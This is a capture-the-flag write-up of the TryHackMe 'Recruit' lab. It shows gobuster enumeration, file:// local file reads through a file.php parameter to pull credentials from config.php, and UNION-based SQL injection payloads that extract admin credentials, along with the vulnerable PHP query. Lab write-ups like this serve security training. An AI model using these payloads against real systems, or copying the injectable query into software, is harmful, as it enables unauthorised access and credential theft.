# TryHackMe — Recruit Challenge Writeup

## Overview

A web application penetration test involving directory enumeration, Server-Side Request Forgery (SSRF), local file read, and SQL injection to escalate from an unauthenticated user to `hr`, then to `admin`.

---

## Step 1: Reconnaissance — Directory Enumeration

Used `gobuster` to enumerate files and directories on the target:

```bash
gobuster dir -u http://<TARGET_IP> \
  -w /usr/share/wordlists/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -x php,html,txt,bak,zip,sql,js \
  -t 50 \
  -o gobuster_results.txt
```

### Key findings:

|Path|Status|Notes|
|---|---|---|
|`/index.php`|200|Login page|
|`/file.php`|200|File fetcher — SSRF entry point|
|`/dashboard.php`|302|Redirects to login (auth required)|
|`/config.php`|200|Empty response (but readable via SSRF)|
|`/api.php`|200|API endpoint|
|`/mail`|301|Mail directory|
|`/phpmyadmin`|301|Database admin panel|

**Username discovered:** `hr`

---

## Step 2: SSRF via `/file.php`

The `/file.php` endpoint accepted a `cv` parameter with a URL. Submitting an external URL returned:

```
Only local files are allowed
```

### Source code analysis

Reading the PHP source via SSRF revealed the filter logic:

```
http://<TARGET_IP>/file.php?cv=file:///var/www/html/file.php
```

Key filter rules in `file.php`:

- Must start with `file://`
- Path is resolved with `realpath()` to prevent traversal
- Must resolve inside `/var/www/html`

### Bypass

Since `file://` was the required protocol and we were restricted to `/var/www/html`, targeted web app files directly.

---

## Step 3: Local File Read — Extracting Credentials

Read the application config file:

```
http://<TARGET_IP>/file.php?cv=file:///var/www/html/config.php
```

**Result:** Password for `hr` user retrieved from `config.php`.

---

## Step 4: HR Flag

Logged in with credentials:

- **Username:** `hr`
- **Password:** (from config.php)

The dashboard code checks `$_SESSION['role']` and displays the flag file:

```php
if ($_SESSION['role'] === 'hr') {
    $flagPath = '/user.txt';
}
```

**`user.txt` flag displayed on dashboard.**

---

## Step 5: SQL Injection — Privilege Escalation to Admin

The candidate search box on the dashboard was vulnerable to SQL injection. Testing with `'` produced:

```
SQL Error: You have an error in your SQL syntax...
```

The vulnerable query:

```php
$query = "SELECT * FROM candidates WHERE name LIKE '%$search%'";
```

### Determining column count

Used `ORDER BY` to find the number of columns:

```
' ORDER BY 4-- -
```

Incremented until an error occurred — confirmed **4 columns**.

### UNION-based injection

Extracted credentials from the `users` table:

```sql
' UNION SELECT username,password,null,null FROM users-- -
```

**Note on `-- -`:** The `--` begins a SQL comment. The trailing space and `-` prevent parsers from stripping the trailing space, ensuring the comment is valid. MySQL's `#` is an alternative.

**Result:** Admin username and password retrieved.

---

## Step 6: Admin Flag

Logged in with admin credentials. The dashboard code serves a different flag file for admins:

```php
if ($_SESSION['role'] === 'admin') {
    $flagPath = '/admin.txt';
}
```

**`admin.txt` flag displayed on dashboard.**

---

## Vulnerability Summary

|Vulnerability|Location|Impact|
|---|---|---|
|SSRF + Local File Read|`/file.php`|Read arbitrary files in `/var/www/html`|
|Credentials in config file|`/var/www/html/config.php`|HR account compromise|
|SQL Injection (UNION-based)|`/dashboard.php?search=`|Admin credential extraction|
|No prepared statements|`dashboard.php`|Full database read access|

---

## Key Takeaways

- **SSRF** doesn't need to reach external hosts to be dangerous — local file reads can expose credentials.
- **Error-based SQL injection** (visible error messages) makes enumeration trivial.
- **UNION injection** requires knowing the column count — use `ORDER BY N` to find it.
- `-- -` is the standard MySQL comment terminator in injection payloads; `#` also works.
- Always read source code when you can — it reveals filter logic and other attack surfaces.